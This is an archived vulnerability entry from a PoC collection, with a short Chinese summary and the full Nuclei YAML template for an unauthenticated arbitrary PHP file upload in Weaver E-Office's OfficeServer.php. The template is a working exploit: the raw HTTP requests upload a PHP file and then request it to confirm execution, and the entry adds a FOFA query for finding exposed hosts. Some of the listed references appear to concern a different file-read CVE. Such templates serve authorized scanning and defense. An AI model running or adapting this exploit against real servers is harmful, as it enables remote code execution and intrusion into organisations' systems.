---
title: 'weaver-office-server-file-upload: OA E-Office OfficeServer.php Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: weaver office server file upload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-office-server-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/AWFHEIN_EfdgUxoFWsuwM-LZWO1bTbAhCPj-V2v3eAW2eLPuVjLmwwTyT_iBraB8r7-Ugp3l4u_XdFavq5IZVCXfpeoJ7T-6pfINxqahxpD0bvHliLdva7Wmtw
references:
- https://www.vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://nvd.nist.gov/vuln/detail/CVE-2022-50993
- https://vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34397
- https://www.sherlockforensics.com/blog/2026-05-01-cve-2022-50993.html
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2022-50993
- https://service.e-office.cn/knowledge/detail/5
- https://www.cnblogs.com/pursue-security/p/17677400.html
- https://www.hillstonenet.com/subscription-security-services/waf-update-service/1_2_21.html
---

# weaver-office-server-file-upload: OA E-Office OfficeServer.php Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AWFHEIN_EfdgUxoFWsuwM-LZWO1bTbAhCPj-V2v3eAW2eLPuVjLmwwTyT_iBraB8r7-Ugp3l4u_XdFavq5IZVCXfpeoJ7T-6pfINxqahxpD0bvHliLdva7Wmtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weaver office server file upload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OA E-Office OfficeServer.php has an arbitrary file upload vulnerability. Attackers can obtain sensitive information on the server through the vulnerability.

## PoC

```yaml
id: weaver-office-server-file-upload

info:
  name: OA E-Office OfficeServer.php Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    OA E-Office OfficeServer.php has an arbitrary file upload vulnerability. Attackers can obtain sensitive information on the server through the vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20OfficeServer.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:weaver:e-office:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="泛微-EOffice"
    product: e-office
    vendor: weaver
  tags: weaver,e-office,oa,rce,intrusive,fileupload,vuln

variables:
  filename: "{{to_lower(rand_base(5))}}"
  string: "weaver-office-server-file-upload"

http:
  - raw:
      - |
        POST /eoffice10/server/public/iWebOffice2015/OfficeServer.php HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryLpoiBFy4ANA8daew

        ------WebKitFormBoundaryLpoiBFy4ANA8daew
        Content-Disposition: form-data;name="FileData";filename="{{filename}}.php"
        Content-Type: application/octet-stream

        <?php echo md5("{{string}}");unlink(__FILE__);?>

        ------WebKitFormBoundaryLpoiBFy4ANA8daew
        Content-Disposition: form-data;name="FormData"

        {'USERNAME':'admin','RECORDID':'undefined','OPTION':'SAVEFILE','FILENAME':'{{filename}}.php'}
        ------WebKitFormBoundaryLpoiBFy4ANA8daew--
      - |
        GET /eoffice10/server/public/iWebOffice2015/Document/{{filename}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '{{md5(string)}}'

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210081da822618e9fe317f90756328d9b1dc8dbcfee1879611c4bd342a2cc71d48ab022100dc76156dc1c388dff508951934fbe64d62143c0eef60a937749fb4c2ece698cd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-office-server-file-upload-oa-e-office-officeserver-php-arbitrary-file-upload.yaml`](../../pocs/2025/2025_weaver-office-server-file-upload-oa-e-office-officeserver-php-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-office-server-file-upload.yaml
- https://www.vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://nvd.nist.gov/vuln/detail/CVE-2022-50993
- https://vulncheck.com/advisories/weaver-e-office-10-0-20221201-unauthenticated-arbitrary-file-read-via-xmlrpcservlet
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34397
- https://www.sherlockforensics.com/blog/2026-05-01-cve-2022-50993.html
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2022-50993
- https://service.e-office.cn/knowledge/detail/5
- https://www.cnblogs.com/pursue-security/p/17677400.html
- https://www.hillstonenet.com/subscription-security-services/waf-update-service/1_2_21.html
